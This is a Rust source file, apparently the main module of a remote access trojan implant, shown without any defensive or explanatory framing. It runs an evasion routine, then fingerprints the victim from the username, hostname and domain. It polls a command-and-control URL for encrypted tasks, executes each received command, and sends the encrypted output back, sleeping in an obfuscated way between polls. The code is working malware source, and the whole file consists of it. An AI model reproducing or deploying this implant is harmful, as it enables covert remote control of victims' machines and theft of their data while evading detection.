mod channel;
mod config;
mod crypto;
mod evasion;
mod exec;
mod sleep;

use base64::{engine::general_purpose::STANDARD as B64, Engine};
use rand::Rng;
use std::time::{Duration, Instant};

/// Build rat_id matching the payroll.ps1 format:
/// base64(rand5:imp_id:username:hostname:domain)
fn build_rat_id(imp_id: &str) -> String {
    let prefix: String = (0..5)
        .map(|_| rand::thread_rng().gen_range(b'a'..=b'z') as char)
        .collect();
    let username = std::env::var("USERNAME").unwrap_or_default();
    let hostname = std::env::var("COMPUTERNAME").unwrap_or_default();
    let domain   = std::env::var("USERDNSDOMAIN").unwrap_or_else(|_| hostname.clone());
    B64.encode(format!("{}:{}:{}:{}:{}", prefix, imp_id, username, hostname, domain))
}

fn main() {
    evasion::evade();

    let cfg     = unsafe { &*(&raw const config::IMPLANT_CONFIG) };
    let key     = cfg.key();
    let iv      = cfg.iv();
    let station = cfg.url();
    let imp_id  = cfg.imp_id();

    let rat_id = build_rat_id(&imp_id);

    let mut last_task = Instant::now();
    const DEAD_MANS_SWITCH: Duration = Duration::from_secs(10 * 3600);

    loop {
        if last_task.elapsed() > DEAD_MANS_SWITCH {
            return;
        }

        if let Some(enc_task) = channel::get_task(&station, &rat_id) {
            if let Ok(task_data) = crypto::decrypt(&enc_task, key, iv) {
                // task_data = "task_id:base64_command"
                if let Some((task_id, b64_cmd)) = task_data.split_once(':') {
                    if let Ok(cmd_bytes) = B64.decode(b64_cmd.trim()) {
                        if let Ok(cmd) = String::from_utf8(cmd_bytes) {
                            last_task = Instant::now();
                            let output    = exec::run(cmd.trim());
                            let b64_out   = B64.encode(output.as_bytes());
                            let plaintext = format!("{}:{}", task_id, b64_out);
                            let encrypted = crypto::encrypt(&plaintext, key, iv);
                            channel::task_io(&station, &encrypted);
                        }
                    }
                }
            }
        }

        let sleep_ms = {
            let configured = exec::SLEEP_MS.load(std::sync::atomic::Ordering::Relaxed);
            if configured > 0 { configured as u64 }
            else { rand::thread_rng().gen_range(5u64..=10u64) * 1000 }
        };
        unsafe { sleep::obf_sleep(sleep_ms as u32) };
    }
}
